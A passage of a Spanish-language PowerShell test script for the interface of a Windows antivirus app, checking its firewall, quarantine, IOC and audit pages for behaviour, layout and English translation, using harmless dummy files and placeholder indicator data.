    $errSnap.Error = 'acceso denegado'
    $fwPage.ApplySnapshot($errSnap)
    Check 'Cortafuegos: si no se puede consultar lo dice' ($fwPage.Summary.Pill.Text -ne 'Activo' -and $fwPage.Summary.Detail.Contains('acceso denegado') -and $fwPage.ProgramsList.Items.Count -eq 0) "pill=$($fwPage.Summary.Pill.Text) detalle=$($fwPage.Summary.Detail)"

    $fwForm = New-Object System.Windows.Forms.Form
    $fwForm.ClientSize = New-Object System.Drawing.Size 1000, 800
    $fwPage.Dock = [System.Windows.Forms.DockStyle]::Fill
    $fwForm.Controls.Add($fwPage)
    $fwPage.ApplySnapshot((New-FwSnapshot))
    $fwForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $fwForm.PerformLayout()
    $fwCards = @(Get-Descendants $fwPage | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $fwOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $fwCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$fwOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Cortafuegos: tarjetas Modo, Programas, Puertos y Reglas' ($fwCards.Count -eq 4) "tarjetas=$($fwCards.Count)"
    Check 'Cortafuegos: nada se sale de su tarjeta al 150 %' ($fwCards.Count -gt 0 -and $fwOverflow.Count -eq 0) (($fwOverflow | Select-Object -First 3) -join ' / ')
    $fwForm.Dispose()
} catch {
    Check 'Cortafuegos: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($fwPage -ne $null) { $fwPage.Dispose() }
}

# Actualizar mientras ya se consulta: la consulta se repite al terminar (no se pierde).
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Threading;
public class FwGateLoader
{
    public ManualResetEvent Gate = new ManualResetEvent(false);
    public int Calls;
    public ClamGuard.FirewallSnapshot Load() { Interlocked.Increment(ref Calls); Gate.WaitOne(10000); return new ClamGuard.FirewallSnapshot(); }
    public Func<ClamGuard.FirewallSnapshot> Loader { get { return Load; } }
}
"@
$fwGate = New-Object FwGateLoader
$fwq = $null
try {
    $fwq = New-Object ClamGuard.FirewallPage -ArgumentList $fwGate.Loader
    Set-UiContext
    $fwq.RefreshStatus()
    $fwqLoading = $fwq.IsLoading
    $fwq.RefreshStatus()
    [void]$fwGate.Gate.Set()
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while (($fwq.IsLoading -or $fwGate.Calls -lt 2) -and $watch.ElapsedMilliseconds -lt 15000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'Cortafuegos: actualizar durante una consulta la repite al terminar' ($fwqLoading -and $fwGate.Calls -eq 2 -and -not $fwq.IsLoading) "consultas=$($fwGate.Calls) cargando=$($fwq.IsLoading)"
} catch {
    Check 'Cortafuegos: la prueba de actualizar dos veces se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($fwq -ne $null) { $fwq.Dispose() }
}
[ClamGuard.L10n]::Load('en')
$fwAllowEn = [ClamGuard.L10n]::T([char]0x00DA + "salo solo para diagnosticar un problema y vuelve al modo Normal al terminar.`n`n" + [char]0x00BF + 'Continuar?')
[ClamGuard.L10n]::Load('es-ES')
Check 'Cortafuegos: el aviso de Permitir todo habla del modo Normal (y en ingles)' ($fwAllowEn.Contains('Normal mode') -and -not $fwAllowEn.Contains('Active')) "en=$fwAllowEn"

# Barrido en ingles: ningun texto visible en espanol.
$fwEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $fwEnForm = New-Object System.Windows.Forms.Form
    $fwEnForm.ClientSize = New-Object System.Drawing.Size 1000, 800
    $fwEn = New-Object ClamGuard.FirewallPage
    $fwEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $fwEnForm.Controls.Add($fwEn)
    foreach ($c in (Get-Descendants $fwEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($fwEnForm)
    $fwEn.ApplySnapshot((New-FwSnapshot))
    $fwEn.SetAppBusy($true)
    $spanish = @('Modo', 'Programas', 'Puertos', 'Reglas activas', 'Aplicar modo', 'Restaurar por defecto', 'Actualizar', 'Todos', 'Abiertos', 'Cerrados',
        'Activo', 'Bloquear todo', 'Permitir todo', 'Regla', 'Programa', 'Protocolo', 'Puerto', 'Entrada', 'Salida', 'Permitir', 'Bloquear', 'Recomendado')
    $fwUntranslated = New-Object System.Collections.ArrayList
    $fwTexts = New-Object System.Collections.ArrayList
    foreach ($c in (Get-Descendants $fwEn)) {
        if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
        [void]$fwTexts.Add([string]$c.Text)
        if ($c -is [ClamGuard.FirewallModeTile]) { [void]$fwTexts.Add($c.Description); [void]$fwTexts.Add($c.Badge) }
        if ($c -is [System.Windows.Forms.ListView]) {
            [void]$fwTexts.Add($c.EmptyText)
            foreach ($col in $c.Columns) { [void]$fwTexts.Add($col.Text) }
            foreach ($it in $c.Items) { foreach ($sub in $it.SubItems) { [void]$fwTexts.Add($sub.Text) } }
        }
    }
    [void]$fwTexts.Add($fwEn.Title); [void]$fwTexts.Add($fwEn.Subtitle)
    foreach ($t in $fwTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $spanish -contains $t) { [void]$fwUntranslated.Add($t) }
    }
    Check 'Cortafuegos: todo traducido al ingles' ($fwUntranslated.Count -eq 0 -and $fwTexts.Count -gt 20) ("sin traducir: " + (($fwUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Cortafuegos: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($fwEnForm -ne $null) { $fwEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
}

Section 'Interfaz: pagina Cuarentena'
Check 'QuarantineDialog ya no existe' ($asm.GetType('ClamGuard.QuarantineDialog') -eq $null)
$qpDir = Join-Path $work 'qpage'
New-Item -ItemType Directory $qpDir | Out-Null
$script:qpChanged = 0
$script:qpAsks = New-Object System.Collections.ArrayList
# Si a todo salvo a marcar el archivo como seguro (la pregunta habla de su huella SHA-256).
$qpAsk = { param($t, $c, $b, $i)
    [void]$script:qpAsks.Add([string]$t)
    if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNo) {
        if (([string]$t).Contains('SHA-256') -and -not ([string]$c).Contains('VirusTotal')) { [System.Windows.Forms.DialogResult]::No } else { [System.Windows.Forms.DialogResult]::Yes }
    } else { [System.Windows.Forms.DialogResult]::OK }
}
function Select-QpItem($page, $threat) {
    foreach ($it in $page.List.Items) { $it.Selected = $false }
    $found = @($page.List.Items | Where-Object { $_.SubItems[1].Text -eq $threat })
    if ($found.Count -gt 0) { $found[0].Selected = $true; $found[0].Focused = $true }
    return ($found.Count -gt 0)
}
$qpForm = $null
try {
    $qpForm = New-Object System.Windows.Forms.Form
    $qpForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $qp = New-Object ClamGuard.QuarantinePage
    $qp.Dock = [System.Windows.Forms.DockStyle]::Fill
    $qpForm.Controls.Add($qp)
    # Con identificadores creados la lista avisa de los cambios de seleccion.
    foreach ($c in (Get-Descendants $qp)) { $null = $c.Handle }
    $qp.Ask = $qpAsk
    $qp.QuarantineChanged = [Action]{ $script:qpChanged++ }
    $qpCols = @($qp.List.Columns | ForEach-Object { $_.Text })
    Check 'Cuarentena: pagina con titulo, resumen y lista con estilo' ($qp -is [ClamGuard.PageBase] -and $qp.Title -eq 'Cuarentena' -and -not $qp.HostScrolls -and $qp.Summary -is [ClamGuard.SummaryCard] -and $qp.List -is [ClamGuard.StyledListView] -and $qp.List.EmptyText.Length -gt 0) "titulo=$($qp.Title)"
    Check 'Cuarentena: mismas columnas que el dialogo' ($qpCols.Count -eq 4 -and $qpCols[0] -eq 'Fecha' -and $qpCols[1] -eq 'Amenaza' -and $qpCols[2] -eq 'Archivo original' -and $qp.List.Columns[3].TextAlign -eq [System.Windows.Forms.HorizontalAlignment]::Right) ($qpCols -join ',')

    $qp.OnPageShown()
    $qpBefore = $qp.List.Items.Count
    $qpFile = Join-Path $qpDir 'pagina.exe'
    Set-Content $qpFile 'contenido para la pagina de cuarentena'
    $qpEntry = [ClamGuard.QuarantineStore]::QuarantineFile($qpFile, 'Test.PaginaCuarentena')
    Check 'Cuarentena: entrada de prueba creada' $qpEntry.Success $qpEntry.Error
    Check 'Cuarentena: la lista no cambia sola' ($qp.List.Items.Count -eq $qpBefore)
    $qp.OnPageHidden()
    $qp.OnPageShown()
    $qpRow = @($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaCuarentena' })
    Check 'Cuarentena: al volver a la pagina aparece la entrada nueva' ($qp.List.Items.Count -eq $qpBefore + 1 -and $qpRow.Count -eq 1 -and $qpRow[0].SubItems[2].Text -eq $qpFile -and $qpRow[0].SubItems[3].Text.Length -gt 0) "antes=$qpBefore despues=$($qp.List.Items.Count)"
    Check 'Cuarentena: el resumen cuenta los archivos' ($qp.Summary.Pill.Text.Length -gt 0 -and $qp.Summary.Detail.Contains([string]$qp.List.Items.Count)) "pill=$($qp.Summary.Pill.Text) detalle=$($qp.Summary.Detail)"

    foreach ($it in $qp.List.Items) { $it.Selected = $false }
    Check 'Cuarentena: sin seleccion no se puede restaurar ni eliminar' ($qp.RefreshButton.Enabled -and -not $qp.RestoreButton.Enabled -and -not $qp.DeleteButton.Enabled -and -not $qp.VirusTotalButton.Enabled)
    $qp.SetAppBusy($true)
    $null = Select-QpItem $qp 'Test.PaginaCuarentena'
    Check 'Cuarentena: ocupada la aplicacion, las acciones siguen disponibles' ($qp.RefreshButton.Enabled -and $qp.RestoreButton.Enabled -and $qp.DeleteButton.Enabled -and $qp.VirusTotalButton.Enabled -and $qp.List.Enabled)

    # Eliminar (con la aplicacion ocupada): pregunta, borra y avisa a la ventana.
    $script:qpAsks.Clear(); $script:qpChanged = 0
    $onClick.Invoke($qp.DeleteButton, @([EventArgs]::Empty))
    $qpLeft = @($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaCuarentena' })
    Check 'Cuarentena: eliminar pregunta, quita la entrada y avisa' ($script:qpAsks.Count -eq 1 -and $qpLeft.Count -eq 0 -and $script:qpChanged -eq 1 -and $qp.List.Items.Count -eq $qpBefore) "preguntas=$($script:qpAsks.Count) cambios=$($script:qpChanged) quedan=$($qpLeft.Count)"
    $qp.SetAppBusy($false)

    # Restaurar: devuelve el archivo a su sitio.
    Set-Content $qpFile 'contenido para restaurar desde la pagina'
    $qpEntry2 = [ClamGuard.QuarantineStore]::QuarantineFile($qpFile, 'Test.PaginaRestaurar')
    $onClick.Invoke($qp.RefreshButton, @([EventArgs]::Empty))
    $sel = Select-QpItem $qp 'Test.PaginaRestaurar'
    $script:qpAsks.Clear(); $script:qpChanged = 0
    Set-UiContext
    $onClick.Invoke($qp.RestoreButton, @([EventArgs]::Empty))
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($qp.IsWorking -and $watch.ElapsedMilliseconds -lt 15000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    $qpLeft = @($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaRestaurar' })
    $qpSetWorking = [ClamGuard.QuarantinePage].GetMethod('SetWorking', [Reflection.BindingFlags]'NonPublic,Instance')
    $qpSetWorking.Invoke($qp, @($true))
    $qpSafeWorking = $qp.SafeToRestart; $qpBlocksWorking = $qp.BlocksExit
    $qpSetWorking.Invoke($qp, @($false))
    Check 'Cuarentena: restaurando no se reinicia ni se sale' ((-not $qpSafeWorking) -and $qpBlocksWorking -and $qp.SafeToRestart -and -not $qp.BlocksExit) "reinicio=$qpSafeWorking salir=$qpBlocksWorking"
    Check 'Cuarentena: restaurar devuelve el archivo, quita la entrada y avisa' ($qpEntry2.Success -and $sel -and -not $qp.IsWorking -and (Test-Path $qpFile) -and $qpLeft.Count -eq 0 -and $script:qpChanged -eq 1 -and $script:qpAsks.Count -eq 3) "preguntas=$($script:qpAsks.Count) cambios=$($script:qpChanged) archivo=$(Test-Path $qpFile)"

    # Al terminar una operacion (un analisis) con la pagina a la vista se ven los archivos nuevos.
    $qp.SetAppBusy($true)
    Set-Content $qpFile 'contenido puesto en cuarentena por un analisis'
    $null = [ClamGuard.QuarantineStore]::QuarantineFile($qpFile, 'Test.PaginaAlTerminar')
    $qpMid = @($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaAlTerminar' }).Count
    $qp.SetAppBusy($false)
    $qpEnd = @($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaAlTerminar' }).Count
    Check 'Cuarentena: al terminar la operacion se ven los archivos nuevos' ($qpMid -eq 0 -and $qpEnd -eq 1) "durante=$qpMid despues=$qpEnd"
    $qp.OnPageHidden()
    $qp.SetAppBusy($true)
    Set-Content $qpFile 'contenido con la pagina oculta'
    $null = [ClamGuard.QuarantineStore]::QuarantineFile($qpFile, 'Test.PaginaOculta')
    $qp.SetAppBusy($false)
    Check 'Cuarentena: oculta, no se relee al terminar la operacion' (@($qp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Test.PaginaOculta' }).Count -eq 0)
    $qp.OnPageShown()

    $qpForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $qpForm.PerformLayout()
    $qpCards = @(Get-Descendants $qp | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $qpOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $qpCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$qpOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Cuarentena: nada se sale de su tarjeta al 150 %' ($qpCards.Count -eq 1 -and $qpOverflow.Count -eq 0) ("tarjetas=$($qpCards.Count) " + (($qpOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Cuarentena: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($qpForm -ne $null) { $qpForm.Dispose() }
}

# Barrido en ingles: ningun texto visible en espanol.
$qpEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    Set-Content $qpFile 'contenido en ingles'
    $null = [ClamGuard.QuarantineStore]::QuarantineFile($qpFile, 'Test.PaginaIngles')
    $qpEnForm = New-Object System.Windows.Forms.Form
    $qpEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $qpEn = New-Object ClamGuard.QuarantinePage
    $qpEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $qpEnForm.Controls.Add($qpEn)
    foreach ($c in (Get-Descendants $qpEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($qpEnForm)
    $qpEn.OnPageShown()
    # El titulo de la pagina lo traduce la cabecera de la ventana.
    $spanish = @('Actualizar', 'Restaurar', 'Eliminar', 'Fecha', 'Amenaza', 'Archivo original', 'Archivos aislados', 'Ver en VirusTotal')
    $qpUntranslated = New-Object System.Collections.ArrayList
    $qpTexts = New-Object System.Collections.ArrayList
    foreach ($c in (Get-Descendants $qpEn)) {
        if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
        [void]$qpTexts.Add([string]$c.Text)
        if ($c -is [System.Windows.Forms.ListView]) {
            [void]$qpTexts.Add($c.EmptyText)
            foreach ($col in $c.Columns) { [void]$qpTexts.Add($col.Text) }
        }
    }
    [void]$qpTexts.Add($qpEn.Title); [void]$qpTexts.Add($qpEn.Subtitle)
    [void]$qpTexts.Add($qpEn.Summary.Detail)
    foreach ($t in $qpTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $spanish -contains $t) { [void]$qpUntranslated.Add($t) }
    }
    $emptyEn = New-Object ClamGuard.QuarantinePage
    $emptyText = $emptyEn.List.EmptyText
    $emptyEn.Dispose()
    Check 'Cuarentena: todo traducido al ingles' ($qpUntranslated.Count -eq 0 -and $qpTexts.Count -gt 10 -and $emptyText.IndexOfAny($accents) -lt 0 -and $emptyText.Contains('quarantine')) ("sin traducir: " + (($qpUntranslated | Select-Object -First 4) -join ' / ') + " vacio=$emptyText")
} catch {
    Check 'Cuarentena: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($qpEnForm -ne $null) { $qpEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
}

Section 'Interfaz: pagina IOC'
Check 'IocDialog ya no existe' ($asm.GetType('ClamGuard.IocDialog') -eq $null)
$script:ipAsks = New-Object System.Collections.ArrayList
$ipAsk = { param($t, $c, $b, $i) [void]$script:ipAsks.Add([string]$t); [System.Windows.Forms.DialogResult]::OK }
function New-IocMatch($type, $indicator, $location, $source) {
    $m = New-Object ClamGuard.IocMatch
    $m.Type = $type; $m.Indicator = $indicator; $m.Location = $location; $m.Source = $source
    return $m
}
$ipForm = $null
try {
    $ipForm = New-Object System.Windows.Forms.Form
    $ipForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $ip = New-Object ClamGuard.IocPage
    $ip.Dock = [System.Windows.Forms.DockStyle]::Fill
    $ipForm.Controls.Add($ip)
    foreach ($c in (Get-Descendants $ip)) { $null = $c.Handle }
    $ip.Ask = $ipAsk
    $ip.OnPageShown()
    $ipCols = @($ip.ResultsList.Columns | ForEach-Object { $_.Text })
    Check 'IOC: pagina con titulo, resumen y lista con estilo' ($ip -is [ClamGuard.PageBase] -and $ip.Title -eq 'Indicadores de compromiso (IOC)' -and -not $ip.HostScrolls -and $ip.Summary -is [ClamGuard.SummaryCard] -and $ip.ResultsList -is [ClamGuard.StyledListView] -and $ip.ResultsList.EmptyText.Length -gt 0) "titulo=$($ip.Title)"
    Check 'IOC: columnas de resultados' ($ipCols.Count -eq 4 -and $ipCols[0] -eq 'Tipo' -and $ipCols[1] -eq 'Indicador' -and $ipCols[3] -eq 'Fuente') ($ipCols -join ',')
    Check 'IOC: el resumen cuenta los indicadores locales' ($ip.Summary.Pill.Text -eq '2 indicadores') "pill=$($ip.Summary.Pill.Text)"

    Check 'IOC: libre sin aviso, con acciones y sin detener' ((-not $ip.BusyNoticeShown) -and $ip.UpdateButton.Enabled -and $ip.SearchButton.Enabled -and -not $ip.CancelButton.Enabled)
    $ip.SetAppBusy($true)
    Check 'IOC: ocupado deshabilita las acciones y muestra el aviso' ($ip.BusyNoticeShown -and -not $ip.UpdateButton.Enabled -and -not $ip.SearchButton.Enabled -and -not $ip.CancelButton.Enabled)
    $script:ipAsks.Clear()
    $onClick.Invoke($ip.SearchButton, @([EventArgs]::Empty))
    Check 'IOC: ocupado no se busca' ((-not $ip.ActionRunning) -and $script:ipAsks.Count -eq 0)
    $ip.SetAppBusy($false)
    Check 'IOC: al terminar se habilitan otra vez' ((-not $ip.BusyNoticeShown) -and $ip.UpdateButton.Enabled -and $ip.SearchButton.Enabled)

    # Sin indicadores: avisa como el dialogo y no busca.
    $ip.IndicatorCount = [Func[int]]{ 0 }
    $ip.OnPageShown()
    Check 'IOC: sin indicadores el resumen lo dice' ($ip.Summary.Pill.Text -eq 'Sin indicadores') "pill=$($ip.Summary.Pill.Text)"
    $script:ipAsks.Clear()
    $onClick.Invoke($ip.SearchButton, @([EventArgs]::Empty))
    Check 'IOC: sin indicadores avisa y no busca' ((-not $ip.ActionRunning) -and $script:ipAsks.Count -eq 1 -and $script:ipAsks[0].Contains('Actualizar IOCs')) "avisos=$($script:ipAsks.Count)"
    $ip.IndicatorCount = $null
    $ip.OnPageShown()

    # Resultados: una fila por coincidencia y el resumen en rojo con el numero.
    $ipMatches = New-Object 'System.Collections.Generic.List[ClamGuard.IocMatch]'
    $ipMatches.Add((New-IocMatch 'file:hashes.sha256' 'abc123' 'C:\x\malo.exe' 'pegasus.stix2'))
    $ipMatches.Add((New-IocMatch 'domain-name:value' 'malo.example' 'Cach' 'pegasus.stix2'))
    $ip.ShowResults($ipMatches, $false)
    Check 'IOC: los resultados se listan y el resumen los cuenta' ($ip.ResultsList.Items.Count -eq 2 -and $ip.ResultsList.Items[0].SubItems[2].Text -eq 'C:\x\malo.exe' -and $ip.Summary.Pill.Text -eq '2 coincidencias') "filas=$($ip.ResultsList.Items.Count) pill=$($ip.Summary.Pill.Text)"
    $ip.ShowResults($ipMatches, $true)
    Check 'IOC: cancelada con coincidencias el resumen dice que se cancelo' ($ip.ResultsList.Items.Count -eq 2 -and $ip.Summary.Pill.Text -eq '2 coincidencias' -and $ip.Summary.Detail.Contains('cancelada')) "detalle=$($ip.Summary.Detail)"
    $ip.ShowResults($ipMatches, $false)
    Check 'IOC: completada con coincidencias no dice cancelada' (-not $ip.Summary.Detail.Contains('cancelada')) "detalle=$($ip.Summary.Detail)"
    $ip.ShowResults((New-Object 'System.Collections.Generic.List[ClamGuard.IocMatch]'), $false)
    Check 'IOC: sin coincidencias lo dice en verde' ($ip.ResultsList.Items.Count -eq 0 -and $ip.Summary.Pill.Text -eq 'Sin coincidencias' -and $ip.ResultsList.EmptyText.Contains('No se encontraron')) "pill=$($ip.Summary.Pill.Text)"

    # Busqueda real: se puede detener mientras dura y libera la ventana al terminar.
    $script:ipRun = New-Object System.Collections.ArrayList
    $ip.ActionRunningHandler = [Action[bool, string]]{ param($r, $s) [void]$script:ipRun.Add($r) }
    Set-UiContext
    $onClick.Invoke($ip.SearchButton, @([EventArgs]::Empty))
    $ipRunning = $ip.ActionRunning -and $ip.IsSearching -and $ip.Enabled -and $ip.CancelButton.Enabled -and -not $ip.SearchButton.Enabled -and -not $ip.UpdateButton.Enabled
    Check 'IOC: buscando se puede detener y no se repite' $ipRunning "accion=$($ip.ActionRunning) detener=$($ip.CancelButton.Enabled)"
    Check 'IOC: buscando la accion se puede cancelar y no impide salir' ($ip.CanCancelAction -and -not $ip.BlocksExit)
    $onClick.Invoke($ip.CancelButton, @([EventArgs]::Empty))
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($ip.ActionRunning -and $watch.ElapsedMilliseconds -lt 60000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'IOC: detener termina la busqueda como cancelada' ((-not $ip.ActionRunning) -and -not $ip.IsSearching -and $ip.SearchStatus.Contains('cancelada') -and $script:ipRun.Count -eq 2 -and $script:ipRun[0] -and -not $script:ipRun[1] -and $ip.SearchButton.Enabled -and -not $ip.CancelButton.Enabled) "estado=$($ip.SearchStatus) avisos=$($script:ipRun -join ',')"
    Check 'IOC: sin buscar no hay accion que cancelar' ((-not $ip.CanCancelAction) -and -not $ip.CancelAction())
    $script:ipRun.Clear()
    Set-UiContext
    $onClick.Invoke($ip.SearchButton, @([EventArgs]::Empty))
    $ipCancelled = $ip.IsSearching -and $ip.CancelAction()
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($ip.ActionRunning -and $watch.ElapsedMilliseconds -lt 60000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'IOC: CancelAction detiene la busqueda' ($ipCancelled -and (-not $ip.ActionRunning) -and -not $ip.IsSearching -and $ip.SearchStatus.Contains('cancelada')) "cancelada=$ipCancelled estado=$($ip.SearchStatus)"

    $ipForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $ipForm.PerformLayout()
    $ipCards = @(Get-Descendants $ip | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $ipOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $ipCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$ipOverflow.Add($card.Title + ': ' + $o) } }
    Check 'IOC: nada se sale de su tarjeta al 150 %' ($ipCards.Count -eq 3 -and $ipOverflow.Count -eq 0) ("tarjetas=$($ipCards.Count) " + (($ipOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'IOC: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($ipForm -ne $null) { $ipForm.Dispose() }
}

# Barrido en ingles: ningun texto visible en espanol.
$ipEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $ipEnForm = New-Object System.Windows.Forms.Form
    $ipEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $ipEn = New-Object ClamGuard.IocPage
    $ipEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $ipEnForm.Controls.Add($ipEn)
    foreach ($c in (Get-Descendants $ipEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($ipEnForm)
    $ipEn.OnPageShown()
    $ipEn.SetAppBusy($true)
    $spanish = @('Tipo', 'Indicador', 'Fuente', 'Indicadores', 'Buscar', 'Resultados', 'Procesos', 'Archivos', 'Registro')
    $ipUntranslated = New-Object System.Collections.ArrayList
    $ipTexts = New-Object System.Collections.ArrayList
    foreach ($c in (Get-Descendants $ipEn)) {
        if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
        [void]$ipTexts.Add([string]$c.Text)
        if ($c -is [System.Windows.Forms.ListView]) {
            [void]$ipTexts.Add($c.EmptyText)
            foreach ($col in $c.Columns) { [void]$ipTexts.Add($col.Text) }
        }
    }
    [void]$ipTexts.Add($ipEn.Subtitle); [void]$ipTexts.Add($ipEn.Summary.Detail); [void]$ipTexts.Add($ipEn.Summary.Pill.Text)
    $ipEnMatches = New-Object 'System.Collections.Generic.List[ClamGuard.IocMatch]'
    $ipEnMatches.Add((New-IocMatch 'file:name' 'x.exe' 'C:\x.exe' ''))
    $ipEn.ShowResults($ipEnMatches, $false)
    [void]$ipTexts.Add($ipEn.Summary.Pill.Text); [void]$ipTexts.Add($ipEn.Summary.Detail); [void]$ipTexts.Add($ipEn.SearchStatus)
    $ipEnLoc = New-Object 'System.Collections.Generic.List[ClamGuard.IocMatch]'
    $ipEnLoc.Add((New-IocMatch 'process:name' 'x.exe' 'Proceso: x.exe (PID 4)' ''))
    $ipEnLoc.Add((New-IocMatch 'file:path' 'C:\x.exe' 'Registro: HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run -> x' ''))
    $ipEn.ShowResults($ipEnLoc, $true)
    [void]$ipTexts.Add($ipEn.Summary.Detail)
    $ipEnLocOk = $ipEn.ResultsList.Items[0].SubItems[2].Text -eq 'Process: x.exe (PID 4)' -and $ipEn.ResultsList.Items[1].SubItems[2].Text.StartsWith('Registry: HKEY_CURRENT_USER\Software')
    $ipEn.ResultsList.Items[1].Selected = $true
    $ipEnLocOk = $ipEnLocOk -and $ipEn.DetailText.StartsWith('Registry: ')
    Check 'IOC: en ingles las ubicaciones de procesos y registro se traducen' $ipEnLocOk ("fila=" + $ipEn.ResultsList.Items[0].SubItems[2].Text + " detalle=" + $ipEn.DetailText)
    Check 'IOC: en ingles la busqueda cancelada con coincidencias lo dice' ($ipEn.Summary.Detail.Contains('canceled')) "detalle=$($ipEn.Summary.Detail)"
    $ipEn.ShowResults((New-Object 'System.Collections.Generic.List[ClamGuard.IocMatch]'), $true)
    [void]$ipTexts.Add($ipEn.Summary.Pill.Text); [void]$ipTexts.Add($ipEn.Summary.Detail); [void]$ipTexts.Add($ipEn.SearchStatus); [void]$ipTexts.Add($ipEn.ResultsList.EmptyText)
    foreach ($t in $ipTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $spanish -contains $t -or $t.Contains('coincidencia') -or $t.Contains('indicadores') -or $t.Contains('cancelada')) { [void]$ipUntranslated.Add($t) }
    }
    Check 'IOC: todo traducido al ingles' ($ipUntranslated.Count -eq 0 -and $ipTexts.Count -gt 15) ("sin traducir: " + (($ipUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'IOC: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($ipEnForm -ne $null) { $ipEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
}

Section 'Interfaz: pagina Auditoria'
Check 'AuditDialog ya no existe' ($asm.GetType('ClamGuard.AuditDialog') -eq $null)
$auTitle = 'Auditor' + [char]0x00ED + 'a de archivos'
$script:auAsks = New-Object System.Collections.ArrayList
$auAsk = { param($t, $c, $b, $i) [void]$script:auAsks.Add([string]$t); [System.Windows.Forms.DialogResult]::OK }
function New-AuditEvent($user, $obj, $mask, $process) {
    $e = New-Object ClamGuard.AuditEvent
    $e.Time = Get-Date
    $e.TimeText = $e.Time.ToString('dd/MM/yyyy HH:mm:ss')
    $e.User = $user; $e.Object = $obj; $e.Mask = [uint32]$mask; $e.Process = $process
    return $e
}
# Lector de eventos compilado: la pagina lo llama desde otro hilo, donde un
# bloque de script de PowerShell no se puede ejecutar.
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class AuditEventQueue
{
    public List<ClamGuard.AuditEvent> Pending = new List<ClamGuard.AuditEvent>();
    public int Reads;
    public int DelayMs;
    public DateTime LastSince;
    public DateTime LastCall;
    public List<ClamGuard.AuditEvent> Take(DateTime since)
    {
        LastSince = since;
        LastCall = DateTime.UtcNow;
        if (DelayMs > 0) System.Threading.Thread.Sleep(DelayMs);
        lock (this) { Reads++; List<ClamGuard.AuditEvent> r = Pending; Pending = new List<ClamGuard.AuditEvent>(); return r; }
    }
    public Func<DateTime, List<ClamGuard.AuditEvent>> Reader { get { return Take; } }
}
"@
$auParsed = [ClamGuard.Audit]::ParseEvent("2026-12-09T10:00:00.0000000Z`tana`tEQUIPO`tC:\datos\informe.docx`t0x10000`tC:\Windows\explorer.exe")
Check 'Auditoria: evento por campos (usuario, objeto, accion, proceso)' ($auParsed -ne $null -and $auParsed.User -eq 'EQUIPO\ana' -and $auParsed.Object -eq 'C:\datos\informe.docx' -and $auParsed.Mask -eq 0x10000 -and $auParsed.Process -eq 'C:\Windows\explorer.exe' -and $auParsed.ActionText.StartsWith('Eliminaci')) "accion=$($auParsed.ActionText)"
$auForm = $null
try {
